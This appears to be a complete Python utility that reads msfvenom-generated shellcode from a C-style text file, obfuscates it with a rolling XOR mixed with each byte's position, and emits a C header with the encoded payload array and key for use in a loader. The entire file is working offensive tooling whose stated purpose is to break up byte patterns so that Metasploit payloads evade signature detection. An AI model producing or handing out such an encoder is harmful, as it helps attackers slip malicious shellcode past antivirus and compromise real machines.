import re
import sys
import os

def index_rolling_encode(shellcode, initial_key):
    """
    Applies a rolling XOR combined with a positional index shift
    to break up repeating byte structures.
    """
    encoded = []
    current_key = initial_key
    
    for i, byte in enumerate(shellcode):
        # XOR the byte with the current key AND the positional index
        # Masking with & 0xFF ensures it stays within a single 8-bit byte boundary
        encrypted_byte = byte ^ current_key ^ (i & 0xFF) & 0xFF
        encoded.append(encrypted_byte)
        
        # 3. Use the ciphertext byte as the next base rolling key
        current_key = encrypted_byte 
        
    return encoded

def process_payload(input_file, output_file, key_hex_str):
    # 1. Parse and validate the hex key parameter
    try:
        # Strip any leading '0x' and convert to an integer byte
        clean_hex = key_hex_str.replace("0x", "")
        initial_key = int(clean_hex, 16)
        if not (0 <= initial_key <= 255):
            raise ValueError
    except ValueError:
        print("[-] Error: The 3rd parameter must be a valid 1-byte hex string (e.g., 0x5A or A5).")
        sys.exit(1)

    try:
        with open(input_file, 'r') as f:
            content = f.read()
    except FileNotFoundError:
        print(f"[-] Error: Input file '{input_file}' not found.")
        sys.exit(1)

    # 2. Extract hex values from msfvenom C strings (e.g., \xfc or \x00)
    hex_matches = re.findall(r'\\x([0-9a-fA-F]{2})', content)
    
    if not hex_matches:
        print("[-] Error: No MSFvenom C-style bytes (\\x00) detected in the input file.")
        sys.exit(1)
        
    # Convert extracted hex strings to raw byte array
    raw_shellcode = bytes(int(h, 16) for h in hex_matches)
    print(f"[+] Successfully parsed {len(raw_shellcode)} bytes from MSFvenom file.")

    # 3. Run the positional rolling encryption
    encrypted_bytes = index_rolling_encode(raw_shellcode, initial_key)

    # 4. Format the output explicitly as clean C source code arrays
    c_output = []
    c_output.append(f"// Generated dynamically from: {input_file}")
    c_output.append(f"// Encryption Profile: Index-Based Rolling XOR (Initial Key: 0x{initial_key:02X})")
    c_output.append(f"unsigned char payload[] = {{")
    
    # Split bytes across rows of 12 for clean scannable readability
    for i in range(0, len(encrypted_bytes), 12):
        chunk = encrypted_bytes[i:i+12]
        hex_line = ", ".join(f"0x{b:02x}" for b in chunk)
        if i + 12 >= len(encrypted_bytes):
            c_output.append(f"    {hex_line}")
        else:
            c_output.append(f"    {hex_line},")
            
    c_output.append(f"}};")
    c_output.append(f"unsigned int payload_len = {len(encrypted_bytes)};")
    c_output.append(f"unsigned char initial_key = 0x{initial_key:02X};")

    # 5. Write back to disk as C code
    with open(output_file, 'w') as f:
        f.write("\n".join(c_output) + "\n")
        
    print(f"[+] Encrypted obfuscated payload written successfully to: {output_file}")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python encode_payload.py <msfvenom_c_file.txt> <output_c_file.h> <hex_key>")
        print("Example manual run: python encode_payload.py msf.txt payload.h 0x7E")
        sys.exit(1)
        
    process_payload(sys.argv[1], sys.argv[2], sys.argv[3])